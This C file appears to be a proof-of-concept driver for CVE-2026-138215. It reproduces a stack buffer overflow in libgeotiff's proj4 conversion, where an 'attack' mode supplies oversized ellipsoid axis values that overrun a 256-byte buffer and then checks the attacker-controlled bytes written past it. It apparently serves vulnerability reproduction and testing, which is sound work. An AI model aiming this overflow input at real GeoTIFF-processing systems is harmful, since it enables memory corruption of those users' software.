/*
 * Driver for CVE-2026-138215: verbatim slices of libgeotiff
 * 75cfca539667c6483e796b24b78ecef72e311a1a libgeotiff/geotiff_proj4.c.
 * The vulnerable sprintf and the szLongLat[256] call site are generated from
 * the pinned source by run.sh; everything else here is harness scaffolding.
 */
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define FALSE 0
#define TRUE 1

enum { Ellipse_WGS_84 = 0, Ellipse_Clarke_1866 = 1,
       Ellipse_Clarke_1880 = 2, Ellipse_GRS_1980 = 3 };

typedef struct {
    int Ellipsoid;
    double SemiMajor;
    double SemiMinor;
} GTIFDefn;

typedef struct { int opaque; } PJ;
typedef struct { int opaque; } PJ_CONTEXT;

static GTIFDefn g_defn;
static int g_readback;
static const char *g_mode;

static char *GTIFGetProj4Defn(GTIFDefn *psDefn)
{
    (void)psDefn;
    return strdup("+proj=longlat");
}

static PJ_CONTEXT *proj_context_create(void) { return (PJ_CONTEXT *)&g_defn; }
static void proj_context_destroy(PJ_CONTEXT *ctx) { (void)ctx; }
static void proj_destroy(PJ *pj) { (void)pj; }
static void CPLFree(void *p) { free(p); }

/* Called immediately after the pinned append; reads a 64-byte window just
 * past szLongLat[256] and compares it with the attacker's digits. */
static PJ *proj_create_crs_to_crs(PJ_CONTEXT *ctx, const char *from,
                                  const char *to, void *area)
{
    (void)ctx; (void)from; (void)area;
    if (g_readback) {
        char expect[4096];
        int chosen = 0, of = 0;
        snprintf(expect, sizeof(expect), "+proj=longlat +a=%.3f +b=%.3f ",
                 g_defn.SemiMajor, g_defn.SemiMinor);
        for (int i = 256; i < 320; i++) {
            of++;
            if (to[i] == expect[i]) chosen++;
        }
        printf("CHOSEN_COUNT chosen=%d of=%d\n", chosen, of);
        printf("BYTES off256=%02x%02x%02x%02x off312=%02x%02x%02x%02x\n",
               (unsigned char)to[256], (unsigned char)to[257],
               (unsigned char)to[258], (unsigned char)to[259],
               (unsigned char)to[312], (unsigned char)to[313],
               (unsigned char)to[314], (unsigned char)to[315]);
        fflush(stdout);
        printf("CASE_DONE mode=%s rc=0\n", g_mode);
        fflush(stdout);
        _exit(0);
    }
    return NULL;
}

#ifdef GUARDED
/* Local control only: no upstream fixed release exists for this bug. */
static int guarded_sprintf(char *dst, const char *fmt, ...)
{
    va_list ap;
    char tmp[1024];
    size_t room = 256 - 14 - strlen(dst) - 1;
    va_start(ap, fmt);
    int n = vsnprintf(tmp, sizeof(tmp), fmt, ap);
    va_end(ap);
    if (n < 0 || room == 0) return 0;
    size_t k = (size_t)n < room ? (size_t)n : room;
    memcpy(dst, tmp, k);
    dst[k] = '\0';
    return n;
}
#define sprintf guarded_sprintf
#endif

#include "slices/ellipsoid.inc"

static int trigger(void)
{
    GTIFDefn *psDefn = &g_defn;
    char *pszProjection = GTIFGetProj4Defn(psDefn);
#include "slices/caller.inc"
#line 1000 "driver.c"
    if (psPJ == NULL) {
        proj_context_destroy(ctx);
        return FALSE;
    }
    return TRUE;
}

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "attack";
    if (strcmp(mode, "safe") == 0) {
        g_defn.Ellipsoid = 32767;
        g_defn.SemiMajor = 6378137.0;
        g_defn.SemiMinor = 6356752.3;
    } else if (strcmp(mode, "attack") == 0) {
        g_defn.Ellipsoid = 32767;
        g_defn.SemiMajor = 1.0e270;
        g_defn.SemiMinor = 1.2345678901234567890123456789e50;
    } else if (strcmp(mode, "wgs84") == 0) {
        g_defn.Ellipsoid = Ellipse_WGS_84;
        g_defn.SemiMajor = 1.0e270;
        g_defn.SemiMinor = 1.2345678901234567890123456789e50;
    } else {
        fprintf(stderr, "mode must be safe|attack|wgs84\n");
        return 2;
    }
    g_mode = mode;
    g_readback = strcmp(mode, "safe") != 0;
#ifdef GUARDED
    g_readback = 0;
#endif
    printf("CASE_BEGIN mode=%s\n", mode);
    int rc = trigger();
    printf("CASE_DONE mode=%s rc=%d\n", mode, rc);
    return 0;
}
